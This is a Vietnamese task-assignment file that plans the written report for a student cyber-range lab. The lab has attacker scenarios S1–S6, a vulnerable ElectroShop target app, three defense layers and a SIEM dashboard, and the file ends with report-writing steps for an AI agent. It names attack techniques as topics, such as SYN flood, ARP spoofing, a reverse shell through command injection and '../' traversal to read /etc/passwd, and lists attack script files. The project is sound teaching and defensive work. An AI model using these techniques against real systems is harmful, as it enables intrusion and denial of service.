  3.3. Thư viện và công cụ sử dụng (Trung)
  3.4. Đóng gói và triển khai hệ thống với Docker Compose & Integration CLI (Trí)
  3.5. Kết quả thực thi và Kiểm thử hệ thống
    3.5.1. Giao diện cửa hàng ElectroShop, Swagger UI và Lab Control Drawer (Trung)
    3.5.2. Giao diện bảng điều khiển tấn công Attacker Control Panel S1–S6 (Trí)
    3.5.3. Giao diện trung tâm giám sát God-View SIEM khi hệ thống hoạt động bình thường (Nguyên)
    3.5.4. Kết quả thực thi và giám sát khi phát động tấn công đa tầng (Khi tắt 3 lớp khiên) (Nguyên, Trí, Trung)
    3.5.5. Kết quả phòng thủ khi kích hoạt 3 lớp khiên (L1, L2, L3) và Reset Lab 1-Chạm (Nguyên, Trí, Trung)
    3.5.6. Kết quả kiểm thử tự động (Unit Tests, 27 kịch bản E2E L7 & 12 kịch bản Integration) (Trung)

KẾT LUẬN VÀ HƯỚNG PHÁT TRIỂN (Trung)
  1. Kết luận
  2. Đánh giá ưu điểm, khuyết điểm
  3. Hướng phát triển
TÀI LIỆU THAM KHẢO (Trung)
PHỤ LỤC (Link GitHub & QR Code) (Trung)
```

---

## PHẦN 5. BẢNG PHÂN CÔNG CHI TIẾT CHO 3 THÀNH VIÊN (NGUYÊN – TRÍ – TRUNG)

### 1. TRẦN THỊ HẠNH NGUYÊN (TV1 — Phụ trách God-View SIEM, UI/UX & Phần Mở đầu)

> **Nguồn tài liệu & File code trong repo để Agent của Nguyên đọc:**
> - Code: `god-view/backend/src/server.ts`, `god-view/backend/src/ring-buffer.ts`, `god-view/backend/src/defense.ts`, `god-view/frontend/app.js`, `god-view/frontend/index.html`, `shared/schemas/telemetry.ts`, `shared/schemas/attack-event.ts`.
> - Docs có sẵn trong repo: `docs/reports/bao-cao-chuyen-sau-god-view-ui.md`, `docs/api/god-view/god-view-api.md`, `docs/api/god-view/integration-contract.md`.

| Mục trong Báo cáo | Nhiệm vụ viết nội dung chi tiết | Sơ đồ / Bảng biểu / Hình ảnh cần làm |
| :--- | :--- | :--- |
| **Phần Mở đầu** | - Tạo **Danh mục hình vẽ**, **Danh mục bảng biểu**.<br>- Viết **Danh sách phân công nhiệm vụ** (theo mẫu trang 5–6 `baocaomau(1).pdf`): lập bảng phân công 3 thành viên (Nguyên, Trí, Trung) và mô tả quy trình làm việc nhóm theo Agile/Scrum với Jira & GitHub.<br>- Viết **Lời nói đầu** (1 trang) và **Giới thiệu đề tài** (1 trang). | - **Bảng phân công nhiệm vụ**.<br>- **Hình 1:** Ảnh chụp bảng quản lý task của nhóm trên Jira / GitHub Projects. |
| **Chương 1 (Mục 1.2.4 & 1.5)** | - **1.2.4:** Viết lý thuyết giao tiếp thời gian thực với WebSocket và thư viện Socket.IO (cơ chế nâng cấp kết nối HTTP Upgrade, truyền phát sự kiện 2 chiều độ trễ thấp).<br>- **1.5:** Viết lý thuyết về mô hình **Phòng thủ chiều sâu 3 lớp (Defense-in-Depth: L1 Network, L2 OS/Kernel, L3 Application)** kết hợp theo dõi tiến trình tấn công **Cyber Kill Chain 5 giai đoạn**. | - **Hình 1.3:** Sơ đồ cơ chế truyền thông thời gian thực qua WebSocket/Socket.IO.<br>- **Hình 1.4:** Sơ đồ kiến trúc Phễu phòng thủ 3 lớp ánh xạ với 5 bước Cyber Kill Chain. |
| **Chương 2 (Mục 2.1.4, 2.2.2, 2.2.4-JSON, 2.3.4)** | - **2.1.4:** Chuẩn hóa chức năng của `God-View SIEM` (3 cổng thu nhận Telemetry, Canvas Isometric 60FPS, 6 bảng Inspector, Kill Chain 5 bước, điều khiển 3 khiên L1/L2/L3, Reset Lab 1-chạm `< 3s`).<br>- **2.2.2:** Cập nhật bảng tổng hợp Use-case và đặc tả Use-case **Giám sát trực quan, Điều khiển 3 Lớp Khiên & Reset Lab 1-Chạm**.<br>- **2.2.4 (Phần JSON Schema):** Đặc tả cấu trúc bản tin `TelemetryLog`, `AttackEvent` (xác thực qua `Ajv`) và `HostTelemetrySample`.<br>- **2.3.4:** Sửa lại thông số `RingBuffer` thành **`300` bản tin** (và điền lại các công thức `O(1)`, `100ms`, `60 FPS` bị mất trong Word); bổ sung mã giả thuật toán `updateKillChainStageFromTag()`. | - **Hình 2.1:** **Sơ đồ Use-case tổng quan** của toàn hệ thống.<br>- **Hình 2.3:** **Sơ đồ tuần tự (Sequence Diagram)** luồng Giám sát Telemetry, Điều khiển Bật/Tắt 3 Lớp Khiên và Reset Lab 1-Chạm.<br>- **Bảng 2.x:** Bảng đặc tả các trường dữ liệu của gói tin `TelemetryLog` & `AttackEvent`. |
| **Chương 3 (Mục 3.2.3, 3.5.3 -> 3.5.5 phần UI)** | - **3.2.3:** Trình bày chi tiết triển khai Module `God-View SIEM` theo từng bước kèm trích dẫn code thật từ `ring-buffer.ts` (lớp `RingBuffer<T>`), `server.ts` (endpoint `POST /api/telemetry`, hàm `updateKillChainStageFromTag`, endpoint `POST /api/lab/reset`), `defense.ts` (lớp `TargetDefense`), và `frontend/app.js` (vẽ 3 vòng khiên `152px`, `126px`, `98px` & hiệu ứng hạt dội ngược).<br>- **3.5.3 – 3.5.5:** Chụp ảnh giao diện God-View ở trạng thái bình thường, trạng thái bị tấn công (Kill Chain báo đỏ `COMPROMISED`, 6 bảng Inspector nhảy số) và trạng thái bật 3 lớp khiên (hạt gói tin nổ tia lửa dội ngược, Kill Chain báo xanh `BLOCKED`). | - **Hình 3.3:** Cấu trúc thư mục `god-view/`.<br>- **Hình 3.x:** Giao diện chính của trung tâm giám sát God-View SIEM.<br>- **Hình 3.x:** Giao diện 6 bảng chuyên sâu trong tab `L2/L4 & OS/L7 INSPECTOR`.<br>- **Hình 3.x:** Giao diện khi hạt gói tin bị chặn tại 3 vòng khiên và sau khi bấm `RESET LAB`. |

---

### 2. LÊ MINH TRÍ (TV2 — Phụ trách Hạ tầng Mạng L2/L4, Nhân HĐH Linux OS/Kernel, Attacker `S1`–`S6` & Khiên L1/L2)

> **Nguồn tài liệu & File code trong repo để Agent của Trí đọc:**
> - Code: `attacker/src/attacks/catalog.ts`, `attacker/src/server.ts`, `attacker/src/services/runs.ts`, `attacker/src/services/telemetry.ts`, `attacker/src/services/receiver.ts`, `attacker/scripts/ssh_chain.py`, `syn_flood.py`, `fd_exhaustion.py`, `sample_transfer.py`, `network_replay.py`, `integration/host_agent.py`, `target-app/defense/l1-enable.sh`, `target-app/defense/l2-enable.sh`, `compose.integration.yaml`, `scripts/integration-lab.sh`.
> - Docs có sẵn trong repo: `docs/attacks/attacker-s1-s4.md`, `docs/defense/layer1-network-defense.md`, `docs/defense/layer2-os-defense.md`, `docs/defense/tv2-network-os-results.md`, `docs/api/attacker/attacker-api.md`.

| Mục trong Báo cáo | Nhiệm vụ viết nội dung chi tiết | Sơ đồ / Bảng biểu / Hình ảnh cần làm |
| :--- | :--- | :--- |
| **Chương 1 (Mục 1.3)** | Viết mới mục **1.3. Cơ chế mạng và quản lý tài nguyên trong nhân hệ điều hành Linux**:<br>- **1.3.1:** Giao thức ARP, bảng `/proc/net/arp` và nguyên lý tấn công **ARP Spoofing (L2 MitM)**.<br>- **1.3.2:** Hàng đợi bán mở `SYN_RECV` (SYN Backlog), tấn công **TCP SYN Flood**, cơ chế **SYN Cookies (`net.ipv4.tcp_syncookies`)** và tấn công **TCP RST Injection**.<br>- **1.3.3:** Hệ thống tệp ảo `/proc`, bảng **File Descriptors (`lsof`, `RLIMIT_NOFILE`, lỗi `EMFILE`)**, cây tiến trình (`pstree`) và **Linux Control Groups (`cgroups v2`: `cpu.max`, `memory.max`, `pids.max`)**.<br>- **1.3.4:** Kiến trúc tường lửa nhân Linux **Netfilter / iptables**. | - **Hình 1.5:** Sơ đồ nguyên lý tấn công ARP Spoofing và cơ chế phòng vệ Static ARP.<br>- **Hình 1.6:** Sơ đồ hàng đợi TCP SYN Backlog khi bị SYN Flood và cơ chế SYN Cookies.<br>- **Hình 1.7:** Sơ đồ thu thập thông số nhân Linux qua `/proc` và `cgroups v2`. |
| **Chương 2 (Mục 2.1.3, 2.2.2, 2.3.1, 2.3.3-L1/L2, 2.4.2)** | - **2.1.3:** Cập nhật chức năng phân hệ Attacker với đầy đủ 6 kịch bản `S1`–`S6`.<br>- **2.2.2:** Đặc tả Use-case **Phát động kịch bản tấn công S1–S6 & Thu thập Telemetry nhân Linux**.<br>- **2.3.1:** Viết mô tả thuật toán & Mã giả (Pseudocode) của **`host_agent.py`** (quét `/proc/net/tcp`, `/proc/net/arp`, `/proc/[pid]/fd` dựng `pstree` và đọc `/sys/fs/cgroup`).<br>- **2.3.3 (Phần L1 & L2):** Cập nhật chính xác tập lệnh của **Khiên L1** (`l1-enable.sh`: khóa Static ARP, chain `SYN_FLOOD_LIMIT` `50/s` burst `100`) và **Khiên L2** (`l2-enable.sh`: `tcp_syncookies=1`, `nofile 256/512`, `cgroups` `cpu.max`, `memory.max 256M`, `pids.max 50`, `usermod -s /sbin/nologin`).<br>- **2.4.2:** Chuẩn hóa kiến trúc mạng Docker `172.30.44.0/24` và chế độ kết nối 2 máy qua LAN/Hotspot. | - **Hình 2.2:** **Sơ đồ tuần tự (Sequence Diagram)** luồng thực thi tấn công `S1`–`S6`, `host_agent.py` đọc `/proc` gửi về God-View và kích hoạt Khiên L1/L2.<br>- **Hình 2.4:** **Sơ đồ kiến trúc triển khai hệ thống 4-Node (`172.30.44.0/24`) và mô hình 2 máy qua LAN/Hotspot**.<br>- **Bảng 2.x:** Bảng danh mục 6 kịch bản tấn công `S1`–`S6`, tham số đầu vào và cơ chế phòng thủ đối ứng. |
| **Chương 3 (Mục 3.2.2, 3.4, 3.5.2, 3.5.4 -> 3.5.5 phần L1/L2)** | - **3.2.2:** Trình bày chi tiết triển khai Module `Attacker Controller & Python Workers` (`catalog.ts`, `runs.ts`, `syn_flood.py`, `fd_exhaustion.py`, `network_replay.py`), Module `Host Telemetry Agent` (`host_agent.py` — trích hàm `tcp_counts`, `process_metrics`, `neighbors`) và Script `l1-enable.sh`, `l2-enable.sh`.<br>- **3.4:** Trình bày đóng gói hệ thống bằng `compose.integration.yaml` và script `./scripts/integration-lab.sh`.<br>- **3.5.2, 3.5.4, 3.5.5:** Chụp màn hình giao diện **Attacker Control Panel (`:19090`)** và lập bảng đối chiếu kết quả đo thực tế trước/sau khi bật Khiên L1 & L2 (lấy số liệu từ `docs/defense/tv2-network-os-results.md`). | - **Hình 3.2:** Cấu trúc thư mục `attacker/` và `integration/`.<br>- **Hình 3.x:** Giao diện **Attacker Control Panel (`:19090`)** khi thực thi `S1`–`S6`.<br>- **Bảng 3.x:** Bảng so sánh kết quả thực nghiệm các chỉ số mạng & HĐH (`SYN_RECV`, ARP, `open_fds/EMFILE`, SSH) khi Khiên L1/L2 Tắt vs Bật. |

---

### 3. NGÔ QUỐC HOÀNG TRUNG (TV3 — Phụ trách Target App `ElectroShop`, Lỗ hổng & Khiên L3 (L7), Kiểm thử & Kết luận)

> **Nguồn tài liệu & File code trong repo để Agent của Trung đọc:**
> - Code: `target-app/server/src/modules/auth/auth.service.ts`, `modules/defense/defense.service.ts`, `modules/defense/guards/dynamic-rate-limit.guard.ts`, `modules/system/system.controller.ts`, `modules/files/files.service.ts`, `modules/documents/documents.service.ts`, `modules/reports/reports.service.ts`, `common/interceptors/telemetry.interceptor.ts`, `database/database.service.ts`, `target-app/client/app.js`, `scripts/attack-l7.mjs`, `target-app/server/test/defense-and-scenarios.e2e-spec.ts`.
> - Docs có sẵn trong repo: `docs/reports/bao-cao-chuyen-sau-l7-target-app.md`, `docs/attacks/l7-attack-scenarios.md`, `docs/defense/layer3-application-defense.md`, `docs/api/target-server/target-server-api.md`.

| Mục trong Báo cáo | Nhiệm vụ viết nội dung chi tiết | Sơ đồ / Bảng biểu / Hình ảnh cần làm |
| :--- | :--- | :--- |
| **Chương 1 (Mục 1.4)** | Viết mới mục **1.4. Các lỗ hổng bảo mật tầng ứng dụng (Layer 7) và cơ chế phòng vệ**:<br>- **1.4.1:** Cơ chế tấn công **SQL Injection (Authentication Bypass)** và phòng vệ bằng **Prepared Statements (Parameterized Queries)**.<br>- **1.4.2:** Tấn công **OS Command Injection** (chèn lệnh shell mở Reverse Shell) và **Path Traversal** (`../` đọc `/etc/passwd`), cách phòng vệ bằng **Input Sanitization & Path Validation**.<br>- **1.4.3:** Tấn công **Brute-force đăng nhập**, **L7 Heavy CPU Exhaustion DoS** (vòng lặp băm SHA-256) và thuật toán **Sliding Window Rate Limiting**. | - **Hình 1.8:** Sơ đồ so sánh xử lý đăng nhập bằng Raw SQL và Prepared Statement.<br>- **Hình 1.9:** Sơ đồ luồng kiểm soát Request qua `DynamicRateLimitGuard` và `TelemetryInterceptor` trong NestJS. |
| **Chương 2 (Mục 2.1.1, 2.1.2, 2.2.2, 2.2.4-CSDL, 2.3.2, 2.3.3-L3)** | - **2.1.1 & 2.1.2:** Chuẩn hóa mô tả chức năng Client & Target Server theo đúng ứng dụng **ElectroShop**.<br>- **2.2.2:** Cập nhật đặc tả Use-case **Giao dịch mua sắm linh kiện trên ElectroShop** và **Phát hiện / Ngăn chặn 5 đòn tấn công tầng ứng dụng L7**.<br>- **2.2.4 (Phần Thiết kế CSDL):** Mô tả chi tiết 4 bảng SQLite WAL (`users`, `products`, `cart_items`, `documents`) theo mẫu bảng CSDL của `baocaomau(2).pdf`.<br>- **2.3.2 & 2.3.3 (Phần L3):** Cập nhật thuật toán phân tích và gắn nhãn `attack_tag` trong `TelemetryInterceptor`, thuật toán giới hạn tần suất `DynamicRateLimitGuard` (`10 requests / 5s` -> `HTTP 429`), và cơ chế 4 cờ động của Khiên L3 (`l3_master`, `anti_sqli`, `rate_limit`, `input_sanitization`) + điền lại các công thức độ phức tạp `O(1)`, `O(N × K)` bị khuyết. | - **Hình 2.5:** **Sơ đồ thiết kế cơ sở dữ liệu (ERD)** của ứng dụng ElectroShop.<br>- **Hình 2.x:** **Sơ đồ tuần tự (Sequence Diagram)** luồng xử lý Request tầng ứng dụng L7 khi Khiên L3 Tắt vs Khiên L3 Bật.<br>- **Bảng 2.x:** Bảng đặc tả 4 bảng CSDL (`users`, `products`, `cart_items`, `documents`) và bảng danh mục REST API Endpoints của Target Server. |
| **Chương 3 (Mục 3.1, 3.2.1, 3.3, 3.5.1, 3.5.6) & Phần Cuối** | - **3.1:** Viết mục **Tổ chức cấu trúc thư mục dự án** (giải thích chi tiết các thư mục `god-view/`, `target-app/`, `attacker/`, `integration/`, `shared/`, `scripts/`).<br>- **3.2.1:** Trình bày chi tiết triển khai Module `ElectroShop & Khiên L3` kèm trích dẫn code thật từ `auth.service.ts`, `dynamic-rate-limit.guard.ts`, `system.controller.ts` (`networkPing` & `reset`), `files.service.ts`, `reports.service.ts` và `telemetry.interceptor.ts`.<br>- **3.3:** Lập bảng tổng hợp **Thư viện và công cụ sử dụng** của toàn dự án.<br>- **3.5.1 & 3.5.6:** Chụp ảnh giao diện **ElectroShop**, **Swagger UI (`/api/docs`)**, **Lab Control Drawer** và lập **Bảng kết quả Kiểm thử tự động (Test Cases)** tổng hợp từ 27 kịch bản E2E (`defense-and-scenarios.e2e-spec.ts`) & 12 kịch bản tích hợp (`god-view/backend/tests/integration.test.ts`).<br>- **Kết luận & Hướng phát triển, Tài liệu tham khảo, Phụ lục:** Viết hoàn chỉnh theo mẫu trang 62–65 của `baocaomau(1).pdf` (kèm link GitHub và mã QR). | - **Hình 3.1:** Cấu trúc thư mục tổng thể và thư mục `target-app/`.<br>- **Hình 3.x:** Giao diện cửa hàng **ElectroShop**, giỏ hàng, kho Datasheet và **Lab Control Drawer**.<br>- **Hình 3.x:** Giao diện **Swagger UI (`/api/docs`)**.<br>- **Hình 3.x:** Ảnh chụp terminal kết quả chạy bộ kiểm thử tự động (`Vitest E2E` & `Integration Test`).<br>- **Bảng 3.x:** Bảng tổng hợp kịch bản kiểm thử (Test Cases) cho 5 kịch bản L7, 6 kịch bản S1–S6 và 3 lớp khiên.<br>- **Hình Phụ lục:** Mã QR dẫn đến kho mã nguồn GitHub. |

---

## PHẦN 6. QUY TRÌNH DÀNH CHO AI AGENT KHI BẠN CỦA BẠN PULL VỀ CHẠY

Khi một thành viên mở máy lên và giao task cho AI Agent (ví dụ: *"Đọc file `docs/baocao/PHAN_CONG_VIET_BAO_CAO.md` và viết toàn bộ phần của Trí (TV2)"*), AI Agent cần thực hiện đúng các bước sau:

1. **Đọc Phần 1, Phần 2 và Phần 3 của file này** để nắm toàn bộ thông số IP (`172.30.44.0/24`), Port (`4000/14000`, `8000/18000`, `9000/19090`), kiến trúc 4-Node, 3 lớp khiên (`L1`, `L2`, `L3`) và 5 giai đoạn Kill Chain.
2. **Đọc các file code và file `.md` chuyên sâu tương ứng với thành viên đó** (đã liệt kê trong hộp trích dẫn ở đầu mỗi bảng trong Phần 5) để lấy chính xác đoạn code thật và số liệu thực nghiệm.
3. **Viết nội dung theo đúng văn phong học thuật của `baocaomau(1).pdf`:**
   - Tuyệt đối không dùng đại từ nhân xưng giao tiếp (*"bạn"*, *"mình"*, *"Trí bật..."*, *"Nguyên vẽ..."*); thay bằng *"Hệ thống"*, *"Phân hệ Attacker"*, *"Trung tâm giám sát God-View"*, *"Máy chủ mục tiêu Target Server"*.
   - Đảm bảo mọi thuật toán ở Chương 2 đều có đủ: **Input**, **Output**, **Mã giả (Pseudocode)**, **Độ phức tạp (Thời gian & Không gian)**.
   - Đảm bảo mọi module ở Chương 3 đều trình bày theo từng **Bước 1, Bước 2, Bước 3...** kèm đoạn **Code Snippet** trích từ source code thực tế.
